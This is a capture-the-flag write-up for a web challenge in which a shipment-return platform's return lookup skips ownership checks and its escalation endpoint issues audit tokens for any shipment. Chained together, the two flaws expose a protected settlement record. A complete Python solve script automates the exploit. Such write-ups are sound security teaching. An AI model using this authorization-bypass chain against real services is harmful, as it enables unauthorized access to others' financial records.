# Waybill

**Event:** RedReaper Qualification 2026
**Category:** web
**Flag:** `RxR{42fa3a9a-876f-469a-8ed4-cf6f96163ab5}`

---

Waybill is a shipment/return management platform: track deliveries, file RMAs, open support
tickets, resolve billing disputes. Logged in as a standard customer
(`redx@waybill.io` / `RedX2026!`), every individual feature looks fine in isolation - the brief
even says so. The authorization gap only shows up when returns, ticket escalation, and
financial audits talk to each other.

::: steps
### Login
`POST /api/auth/login` with the provided customer credentials.

### BOLA on the return lookup
`RET-0003` belongs to `cust_internal_sys`, not us, but `GET /api/returns/number/RET-0003` never
checks ownership - it hands back the internal return record anyway, leaking its
`linked_financial_ref` (`finrec_settle_099`) and its **internal** shipment id
(`ship_int_fin_099`).

### Escalate a ticket carrying the internal shipment id
Open a ticket, then `POST /api/tickets/{id}/escalate` with `shipment_id` set to the leaked
internal shipment id. The server mints a `refund_audit_token` with no check that the shipment
actually belongs to the caller.

### Spend the token on the leaked settlement record
`GET /api/finance/records/{ref}` with `X-Audit-Token: <token>` returns the protected settlement
record - and its `internal_notes` field holds the flag.
:::

::: insight
Steps 2 and 3 are the real bug, and exactly what the brief hints at: the return lookup ignores
ownership, and the dispute-escalation endpoint will mint a legitimate audit token for a shipment
the caller has no relationship with at all. Neither endpoint is broken on its own - the gap only
opens when a return's leaked reference is fed into the escalation flow.
:::

::: spoiler Show the full solve script
```python title="solve.py"
#!/usr/bin/env python3
"""
Waybill (Web) — RedReaper qualifier

  1. Login.                                        POST /api/auth/login
  2. BOLA on the return lookup: RET-0003 belongs to cust_internal_sys, but
     the endpoint never checks ownership, so it hands back the internal
     return ret_int_r003 — leaking its linked_financial_ref and internal
     shipment id.                                  GET /api/returns/number/RET-0003
  3. Escalate a ticket, passing the *internal* shipment id as the linked
     shipment. The server mints a refund_audit_token with no check that the
     shipment is ours.                              POST /api/tickets/{id}/escalate
  4. Spend the token on the settlement record the leaked ref pointed at.
                                                    GET /api/finance/records/{ref}
"""
import re, requests

BASE = "https://<instance>.redx.site"
EMAIL, PASSWORD = "redx@waybill.io", "RedX2026!"

s = requests.Session()
s.headers.update({"Content-Type": "application/json", "Origin": BASE, "Referer": BASE + "/"})

r = s.post(BASE + "/api/auth/login", json={"email": EMAIL, "password": PASSWORD})
me = r.json()["customer"]

TARGET_RETURN = "RET-0003"
ret = s.get(BASE + f"/api/returns/number/{TARGET_RETURN}").json()["return"]
fin_ref, ship_id = ret["linked_financial_ref"], ret["shipment_id"]

tkt = s.post(BASE + "/api/tickets/", json={
    "subject": "Settlement discrepancy - Q3 batch",
    "category": "billing",
    "message": "Requesting financial dispute review of the Q3 settlement batch.",
    "linked_shipment_id": ship_id,
}).json()["ticket"]
esc = s.post(BASE + f"/api/tickets/{tkt['id']}/escalate",
             json={"reason": "Settlement discrepancy requires financial dispute review",
                   "shipment_id": ship_id})
token = esc.json()["ticket"]["refund_audit_token"]

rec = s.get(BASE + f"/api/finance/records/{fin_ref}",
            headers={"X-Audit-Token": token}).json()["record"]

print(re.search(r"RxR\{[^}]+\}", rec["internal_notes"]).group(0))
```
:::

## Flag

```
RxR{42fa3a9a-876f-469a-8ed4-cf6f96163ab5}
```
